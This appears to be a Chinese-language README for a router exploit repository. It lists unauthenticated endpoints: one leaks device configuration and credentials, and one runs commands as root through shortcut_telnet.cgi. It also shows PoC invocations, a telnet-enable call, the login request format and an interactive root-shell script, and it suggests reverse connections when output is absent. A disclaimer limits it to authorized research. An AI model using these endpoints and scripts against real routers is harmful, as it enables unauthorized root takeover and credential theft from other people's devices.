# 接口说明

所有路径相对于 `http://<router-ip>/`。以下内容仅用于授权设备研究。

## 预认证信息泄露

```text
GET /cgi-bin/ajax?ajaxmethod=get_web_config&_=<random>&token=<urlencoded UA>
```

无需登录。返回内容可能包含设备配置和凭据，禁止公开实际输出。

对应 PoC：

```bash
python3 poc/info_leak.py http://192.168.1.1
```

## 预认证命令执行

```text
GET /cgi-bin/shortcut_telnet.cgi?<urlencoded command>
```

无需登录，以 root 权限执行。命令写入 `/var/fiberweb_telnet.sh`。查询串可用长度约 256 字节。

示例：

```bash
python3 poc/rce.py http://192.168.1.1 'uname -a'
```

如果响应没有命令输出，可以改用短命令、文件写入、反向连接或分块执行。

## telnet 开启接口

```text
GET /telnet?enable=1&key=<device-specific-key>
```

key 与设备相关，本仓库不提供。端口 23 已开启时不需要调用。

```bash
python3 poc/enable_telnet.py http://192.168.1.1 --key '<your-device-key>'
```

## AJAX 请求

### GET

```text
GET /cgi-bin/ajax?ajaxmethod=<method>&_=<random>&token=<urlencoded UA>
```

请求头：

```text
X-XSRF-TOKEN: sha256(query)
X-Requested-With: XMLHttpRequest
```

### POST

```text
POST /cgi-bin/ajax
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-XSRF-TOKEN: sha256(body)
X-Requested-With: XMLHttpRequest
```

### 登录

1. `GET /cgi-bin/ajax?ajaxmethod=get_refresh_sessionid...`，读取 JSON 中的 `sessionid`。
2. `POST /cgi-bin/ajax`，参数：

```text
ajaxmethod=do_login
username=<username>
loginpd=sha256(password)
port=0
sessionid=<sessionid>
```

密码只从交互输入或环境变量读取，仓库不保存。

## 交互式 telnet

```bash
./scripts/target_shell.sh <router-ip>
```

脚本会提示输入 root/telnet 密码。`TELNET_KEY` 可选；未提供且端口 23 关闭时脚本退出。按 `Ctrl-]` 退出。
